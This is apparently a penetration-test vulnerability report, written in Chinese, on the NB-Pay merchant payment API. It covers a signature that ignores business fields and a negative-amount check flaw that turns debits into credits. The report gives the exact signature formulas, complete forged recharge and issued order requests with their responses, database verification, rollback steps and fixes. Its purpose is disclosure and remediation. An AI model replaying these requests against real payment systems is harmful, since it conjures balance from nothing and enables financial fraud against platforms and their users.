# NB-Pay 商户资金接口：验签不绑定业务字段 + 负值 amount 反转成加款

## 一句话
持任一商户 apiKey，`sign` 恒为 `md5(apiKey.toLowerCase())`（与金额/单号/商户号无关）；
`amount` 传负值时，扣款逻辑 `subtract` 反转为加款 → 余额凭空增加，平台侧无对应扣款。

## 前置条件
- 可达的 8893 端口（`http://<HOST>:8893`），直连，不走代理
- 任一商户：`merchantid`（= 商户用户表 user_id）、`merchantwalletaddress`、`api_key`
  - 这些常被管理后台「商户列表」接口一次性明文下发
- recharge 需一个已存在的 `user_info.user_id`；issued 需一个已存在的 `wallet_info.wallet_address`
- 自控测试账号，且先记录基线余额（回滚判据）

## 缺陷一：签名串拼接逻辑反转（createSign）
```java
// com.nb.middle.utils.VerifySignatureUtil#createSign（缺陷形态）
if (StringUtils.isEmpty(merchantid))   { inputBuilder.append(merchantid); }
if (StringUtils.isEmpty(orderid))      { inputBuilder.append(orderid); }
if (StringUtils.isEmpty(amount))       { inputBuilder.append(amount); }
// ...条件整体写反：只有「空」的字段才进签名串
input = inputBuilder.toString().toLowerCase();
return md5(input);
```
后果：**非空**的 amount / orderid / merchantorderid / currency / walletaddress 全都不在签名串内。
任何一次合法请求都可被改业务字段后原样重放。

实测签名公式（已验）：
| 接口 | sign |
|---|---|
| `/merchant/api/issued/create-order` | `md5(apiKey.toLowerCase())` |
| `/merchant/api/recharge/create-order` | `md5(apiKey.toLowerCase())` |
| `/merchant/api/queryBalance` | `md5((apiKey + "nullnull").toLowerCase())` |
| `/merchant/api/query-order` | `md5((apiKey + "null").toLowerCase())` |

## 缺陷二：金额只判上限、不判符号（源码行号）
```java
// AdminRechargePointServiceImpl.java
// L198-202：只判「金额 > 余额」，没有 <=0 / 符号 / 零值校验
private void validateRechargeAmount(BigDecimal balance, BigDecimal amount) {
    if (compare(balance, amount) < 0) throw USER_RECHARGE_AMOUNT_ERROR;
}
// L224-226（issued）：同样漏负值
if (compare(issuedAmount, merchantWalletInfo.getWalletBalance()) > 0)
    throw USER_RECHARGE_AMOUNT_ERROR;
// L128-138：负 amount 让 subtract 变成加
if (compare(wallet_balance, rechargeAmount) > 0)
    wallet_balance = subtract(wallet_balance, rechargeAmount);
```

## 复现 1：recharge 负值单 → 指定用户钱包凭空加钱
```
POST /merchant/api/recharge/create-order HTTP/1.1
Host: <HOST>:8893
Content-Type: application/json

{"amount":"-0.01","currency":"CNY","merchantid":"<MERCHANT_ID>",
 "merchantorderid":"NEG-R1-<ts>","merchantwalletaddress":"<MERCHANT_WALLET>",
 "note":"kb-test","notifyurl":"http://127.0.0.1:1/notify",
 "sign":"<SIGN=md5(apiKey.lower())>","userId":"<USER_ID>"}
```
回显：`HTTP 200 {"code":200,"msg":"success","data":{"orderid":"CZ...","amount":"-0.01"}}`

DB 侧（只读交叉验证）：
```
wallet_info:<USER_ID>          available 19997.96 / wallet_balance 0.00 → 0.01
account_change_record:<order>  before 19997.96 → after 19997.97, change_count -0.01
```
把 amount 换成 `-1.00` 再发一次 → 总余额再 +1.00（1.01）；
`admin_recharge_point` 落 `transaction_amount=-1.00 / actual_transaction_amount=-0.99 / handling_fee=-0.01 / transaction_state=0`。

负值单真实落库，可由商户只读接口回查（sign 与订单号无关）：
```
GET /merchant/api/query-order?merchantid=<MERCHANT_ID>&currency=CNY
    &merchantorderid=NEG-R1-<ts>&orderid=<ORDERID>&sign=<md5((apiKey+"null").lower())>
→ 200 {"code":200,"data":{"orderid":"...","amount":"-1.00","orderstate":"0"}}
```

## 复现 2：issued 负值单 → 商户自身钱包凭空加钱（变现更直接）
```
POST /merchant/api/issued/create-order
{"amount":"-1.00","currency":"CNY","merchantid":"<MERCHANT_ID>",
 "merchantorderid":"NEG-I1-<ts>","merchantwalletaddress":"<MERCHANT_WALLET>",
 "notifyurl":"http://127.0.0.1:1/notify","sign":"<SIGN>",
 "userwalletaddress":"<USER_WALLET>"}
```
回显 `200 {"code":200,"data":{"orderid":"XF...","amount":"-1.00"}}`

DB：`merchant_wallet_info.wallet_balance 0.00 → 1.01`；
`account_change_record(user_type=1, change_type=5)` before 0.00 → after 1.01, change_count -1.00。
商户 `wallet_balance` 即提现申请扣减的余额字段（据提现模型 withdrawAmount/wallet_balance），
因此这条路径可直接指向资金外流（本条未实际提现）。

## 净影响（为什么算「凭空新增」）
`notifyurl` 指向 `127.0.0.1:1` 不可达、`transaction_state=0` 未结算，
平台侧**未产生对应扣款**，账本上却多了余额 → 净凭空新增资金，非仅状态错乱。

## 阴性对照（证明验签分支确实在跑）
- `sign=md5('')` → 业务码 6028
- 省略 sign → 2001（缺参）
- 同一 sign 下改 amount 正负 / 改 currency → 均 200 ⇒ 这些字段不在签名内
- queryBalance 把 CNY 改 USD 仍 200

## 回滚（必须做）
1. 用等额正值单 `+1.01` 走正常业务流把用户总余额精确还原（本例回到 19997.96/0.00）；
2. 商户钱包用 `UPDATE merchant_wallet_info SET wallet_balance=0.00`（自控商户）还原；
3. 不触碰其它用户/商户余额、不批量建单、不提现。

## 失败常见原因
① apiKey 未 toLowerCase；② queryBalance 少拼两个 `"null"`、query-order 少拼一个；③ merchantid 传成商户号而非 user_id（6029 商户解析墙）；④ walletaddress/userId 不存在或不属于该商户；⑤ 已修复（amount<=0 被 4xx 拦）；⑥ 经过系统代理导致响应被污染。

## 修复方向
1. createSign 去掉 isEmpty 反逻辑，append 全部业务字段并按参数名排序拼接（或走 HMAC + nonce + timestamp）；
2. amount 校验 `/^\d+(\.\d{1,2})?$/` 且 `> 0`，统一用 BigDecimal 的 subtract 并校验余额充足；
3. 建单加幂等（merchantorderid 唯一索引）与重放防护。